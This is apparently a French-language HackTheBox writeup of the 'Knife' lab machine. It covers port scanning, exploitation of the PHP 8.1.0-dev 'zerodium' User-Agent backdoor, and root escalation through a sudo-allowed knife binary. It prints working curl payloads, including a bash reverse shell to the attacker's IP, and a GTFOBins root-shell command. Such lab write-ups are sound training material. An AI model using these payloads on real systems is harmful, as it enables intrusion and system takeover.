---
description: >-
  Knife HackTheBox Easy Linux machine writeup covering PHP 8.1.0-dev - 'User-Agent' remote code execution [RCE] and abusing Sudoers Privilege (Knife Binary) [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Knife HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/347" %}

{% hint style="warning" %}
Skills:

* PHP 8.1.0-dev - 'User-Agent' Remote Code Execution \[RCE]
* Abusing Sudoers Privilege (Knife Binary) \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{EE253AC9-7772-41F8-9BF0-FEEA0B28310E}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (965).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.10.242 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{6265CB65-8828-40B2-8808-99EB369C51DA}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/{6B2860F0-3B0F-47EE-BA9E-A790D67446EE}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV 10.10.10.242 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{3CD8FB85-8D30-4D80-941A-AE3D16241BF1}.png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (966).png" alt=""><figcaption></figcaption></figure>

Avec l'outil **WhatWeb**, on identifie une version vulnérable de PHP :

```bash
whatweb http://10.10.10.242
# Résultat : PHP 8.1.0-dev
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (967).png" alt=""><figcaption></figcaption></figure></div>

## **Exploitation - RCE via `User-Agent`**

on trouve une vulnerabilite associe au user-agent de php de cette version

{% embed url="https://www.exploit-db.com/exploits/49933" %}

Une vulnérabilité dans `User-Agent` permet d'exécuter du code à distance.

1. **Exécution de commande simple**\
   Envoyez une requête HTTP avec un `User-Agent` modifié :

```bash
curl -s -X GET http://10.10.10.242 -H "User-Agentt: zerodiumsystem('id');"
```

Résultat : Le groupe utilisateur `james` apparaît dans la réponse.

<figure><img src="../../../.gitbook/assets/image (969).png" alt=""><figcaption></figcaption></figure>

2. **Obtention d'un reverse shell**\
   Configurer un listener sur votre machine :

```bash
nc -nvlp 443
```

Puis envoyer la commande pour exécuter un reverse shell :

```bash
curl -s -X GET http://10.10.10.242 -H "User-Agentt: zerodiumsystem('bash -c \"bash -i >& /dev/tcp/10.10.14.26/443 0>&1\"');"
```

<figure><img src="../../../.gitbook/assets/image (970).png" alt=""><figcaption></figcaption></figure>

3. **Amélioration de l'expérience dans le shell**\
   Rendre le terminal plus interactif :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag User.txt

<figure><img src="../../../.gitbook/assets/image (971).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

**Analyse des permissions Sudo**

En exécutant `sudo -l`, on observe que l'utilisateur peut exécuter le binaire `knife` en tant que root :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{0CD289DE-20E3-4A68-90F7-809556CDC11A}.png" alt=""><figcaption></figcaption></figure></div>

Ce binaire est référencé sur GTFOBins comme permettant une élévation de privilèges.

{% embed url="https://gtfobins.github.io/gtfobins/knife/#sudo" %}

<figure><img src="../../../.gitbook/assets/{C093739F-84FF-462F-9D70-48951E7337C1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation**

Utilisez la commande ci-dessus pour obtenir un shell root.

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

<figure><img src="../../../.gitbook/assets/image (972).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (973).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{596F43C4-0308-44B2-93F2-FD4003DA47F5}.png" alt="" width="518"><figcaption></figcaption></figure>
